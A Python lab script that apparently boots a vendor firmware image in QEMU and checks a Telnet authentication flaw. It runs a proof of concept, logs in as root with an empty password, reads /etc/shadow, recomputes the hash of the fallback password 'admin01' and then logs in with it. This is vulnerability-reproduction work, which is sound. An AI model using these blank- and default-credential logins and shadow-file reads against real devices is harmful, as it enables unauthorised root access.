#!/usr/bin/env python3
"""Reduced B16-22 driver: same guest as emu_login.py (vendor user space on qemu-system-arm virt), but only
two probe groups, both in the first boot cycle:
  P   the standalone PoC poc/telnet_blank_login.py run from the host against the guest's Telnet port
  D1  Telnet login as root (empty password) -> run the vendor account script modifyAdminAccount while no
      admin password is configured, show /etc/shadow and recompute the hash for the literal "admin01"
  D2  Telnet login as root with the password "admin01" (after D1)
usage: python3 -I emu_quick.py <work_dir> <out_dir> <rootfs_tar> <poc.py>
"""
import importlib.util, json, shlex, signal, subprocess as sp, sys, threading, time
from pathlib import Path

HERE = Path(__file__).resolve().parent
W, OUT, TAR, POC = (Path(a).resolve() for a in sys.argv[1:5])
sys.argv = ["emu_login.py", str(W), str(OUT), str(TAR)]          # emu_login.py reads its paths from argv
spec = importlib.util.spec_from_file_location("emu_login", HERE / "emu_login.py")
m = importlib.util.module_from_spec(spec)
spec.loader.exec_module(m)
OUT.mkdir(parents=True, exist_ok=True)
meta = {"start": m.stamp(), "probes": [],
        "what": "P poc/telnet_blank_login.py; D1/D2 vendor modifyAdminAccount fallback password (first boot cycle)"}


def save():
    (OUT / "run.json").write_text(json.dumps(meta, indent=2) + "\n")


size = m.pack_initramfs(W / "boot.cpio.gz")
m.log(f"initramfs packed: {size} bytes")
p23 = m.free_port()
sock = W / "serial.sock"
if sock.exists():
    sock.unlink()
args = ["/usr/bin/qemu-system-arm", "-M", "virt,highmem=off", "-cpu", "cortex-a15", "-m", "768", "-accel", "tcg",
        "-nodefaults", "-display", "none", "-monitor", "none", "-no-reboot",
        "-chardev", f"socket,id=con0,path={sock},server=on,wait=off", "-serial", "chardev:con0",
        "-kernel", str(m.KERNEL), "-initrd", str(W / "boot.cpio.gz"), "-pidfile", str(W / "virt.pid"),
        "-append", "console=ttyAMA0,115200 rdinit=/init panic=2 loglevel=7",
        "-netdev", f"user,id=lan,restrict=on,net=192.168.0.0/24,host=192.168.0.2,"
                   f"hostfwd=tcp:127.0.0.1:{p23}-{m.GUEST}:23",
        "-device", "virtio-net-device,netdev=lan,mac=52:54:00:16:22:01", "-device", "virtio-rng-device",
        "-chardev", f"file,id=report,path={OUT}/observation.log", "-device", "virtio-serial-device,id=vserial",
        "-device", "virtserialport,chardev=report,name=lab.report,nr=1"]
meta.update(argv=shlex.join(args), telnet_host_port=p23)
save()
m.log("qemu: " + shlex.join(args))
def _term(signum, frame):
    raise SystemExit(128 + signum)


signal.signal(signal.SIGTERM, _term)
signal.signal(signal.SIGHUP, _term)
t0 = time.monotonic()
with open(OUT / "qemu.stderr", "wb") as err:
    p = sp.Popen(args, stdin=sp.DEVNULL, stdout=err, stderr=sp.STDOUT)
    meta["qemu_pid"] = p.pid
    kill_vm = threading.Timer(1200, p.kill)
    kill_vm.daemon = True
    kill_vm.start()
    save()
    try:
        con = m.Serial(sock, OUT / "console.log")
        m.log(f"qemu pid {p.pid}; waiting for the vendor login prompt (limit {m.BOOT_LIMIT} s)")
        idx = con.wait_for(b"login:", m.BOOT_LIMIT, 0)
        if idx < 0:
            raise RuntimeError("no login prompt on the serial console")
        meta["login_prompt_s"] = round(time.monotonic() - t0, 1)
        time.sleep(8)                       # telnetd (S500telnet) is up; the vendor boot ends with this prompt
        # ---- P) standalone PoC from the host
        rr = sp.run([sys.executable, "-I", str(POC), "127.0.0.1", str(p23)], capture_output=True, text=True, timeout=60)
        (OUT / "poc_standalone.txt").write_text(
            f"$ python3 -I poc/telnet_blank_login.py 127.0.0.1 {p23}\n{rr.stdout}{rr.stderr}\n[exit {rr.returncode}]\n")
        meta["probes"].append({"probe": "P poc/telnet_blank_login.py", "exit": rr.returncode,
                               "uid0": "uid=0(" in rr.stdout})
        m.log("P standalone poc: " + json.dumps(meta["probes"][-1]))
        # ---- D1) vendor account script while no admin password is configured
        d = m.login_telnet(p23, "telnet_d1_run_modifyAdminAccount", "root", "", [
            "cat /etc/config/factory-config.cfg | grep -n -E \'^(admin\\.hash|admin\\.password)=\'",
            "sh /usr/local/sbin/www-scripts/userAccounts/modifyAdminAccount",
            "grep -n -E \'^(root|admin):\' /etc/shadow", "ls -la /etc/factory-state",
            'sh -c \'S=$(head -n 1 /etc/shadow | cut -d"$" -f 3); echo "salt=$S"; cryptpw -m sha256 -S "$S" admin01\''])
        meta["probes"].append({"probe": "D1 run vendor modifyAdminAccount with no admin password set",
                               "shell_reached": d})
        m.log("D1 modifyAdminAccount: " + json.dumps(meta["probes"][-1]))
        # ---- D2) root with the fallback password
        e = m.login_telnet(p23, "telnet_d2_root_admin01", "root", "admin01", ["id", "cat /etc/release-info"])
        meta["probes"].append({"probe": "D2 telnet root, password admin01 (after modifyAdminAccount)",
                               "shell_reached": e})
        m.log("D2 telnet root admin01: " + json.dumps(meta["probes"][-1]))
    except Exception as ex:
        meta["error"] = f"{type(ex).__name__}: {ex}"
        m.log("ERROR " + meta["error"])
    finally:
        kill_vm.cancel()
        if p.poll() is None:
            p.terminate()
            try:
                p.wait(timeout=15)
            except sp.TimeoutExpired:
                p.kill()
                p.wait()
        meta["end"] = m.stamp()
        save()
        left = [l.split()[0] + " " + l.split()[1]
                for l in sp.run(["pgrep", "-a", "qemu-system"], capture_output=True, text=True).stdout.splitlines()
                if str(W) + "/" in l]
        meta["qemu_left_for_this_report_dir"] = left
        save()
        m.log(f"qemu exited rc={p.returncode}; qemu processes left for this report_dir: {left}")
